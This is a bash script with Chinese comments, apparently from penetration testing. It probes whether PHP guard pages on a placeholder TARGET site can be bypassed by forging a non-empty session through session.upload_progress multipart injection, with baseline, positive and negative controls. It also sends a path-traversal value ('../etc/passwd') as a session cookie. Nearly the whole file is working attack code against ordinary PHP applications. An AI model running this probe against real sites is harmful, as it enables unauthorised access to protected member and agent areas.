#!/bin/bash
# session.upload_progress 伪造非空会话测试（带阳/阴性对照）
UA="Mozilla/5.0"; SID=aaaabbbbccccddddeeeeffff00001111
printf 'AAAA' > up.txt
GUARDS="/agent/main.php /vip/member.php /foot/main.php /vip/top.php /agent/accounts.php"

echo "== 阳性对照：非法 SID 应触发 session_start Warning =="
curl -s --noproxy '*' -A "$UA" -H "Cookie: PHPSESSID=../etc/passwd" http://TARGET/vip/member.php | head -c 300

echo "== 基线 =="
for g in $GUARDS; do
  printf "%-24s %s\n" "$g" "$(curl -s --noproxy '*' -A "$UA" http://TARGET$g | tee /tmp/b | md5sum | cut -c1-12) $(wc -c </tmp/b)"
done

echo "== 注入 upload_progress（每个守卫页各一次） =="
for g in /agent/main.php /vip/member.php /foot/main.php; do
  curl -s --noproxy '*' -A "$UA" -H "Cookie: PHPSESSID=$SID" \
    -F "PHP_SESSION_UPLOAD_PROGRESS=PROGTOKEN" -F "file=@up.txt;filename=p.txt" \
    -o /dev/null -w "inject $g -> %{http_code}|%{size_download}\n" http://TARGET$g
  sleep 0.3
done

echo "== 同 SID 重取守卫页（与基线逐字节比对） =="
for g in $GUARDS; do
  printf "%-24s %s\n" "$g" "$(curl -s --noproxy '*' -A "$UA" -H "Cookie: PHPSESSID=$SID" http://TARGET$g | tee /tmp/a | md5sum | cut -c1-12) $(wc -c </tmp/a)"
done

echo "== 阴性对照：同 multipart 但无 upload_progress 字段 + 随机 SID =="
curl -s --noproxy '*' -A "$UA" -H "Cookie: PHPSESSID=11110000ffffeeeeddddccccbbbbaaaa" \
  -F "notprogress=x" -F "file=@up.txt;filename=p.txt" -o /dev/null -w "neg -> %{http_code}|%{size_download}\n" http://TARGET/agent/main.php
curl -s --noproxy '*' -A "$UA" -H "Cookie: PHPSESSID=$(head -c16 /dev/urandom|xxd -p)" http://TARGET/vip/member.php | md5sum

# 判据：注入后任一守卫页长度/md5 偏离基线 = 守卫只判会话非空，可绕过；全部一致 = 校验具体键名（或特性不存在）。
# 版本门槛：session.upload_progress 自 PHP 5.4.0 起才有；PHP 5.3 构建直接判死。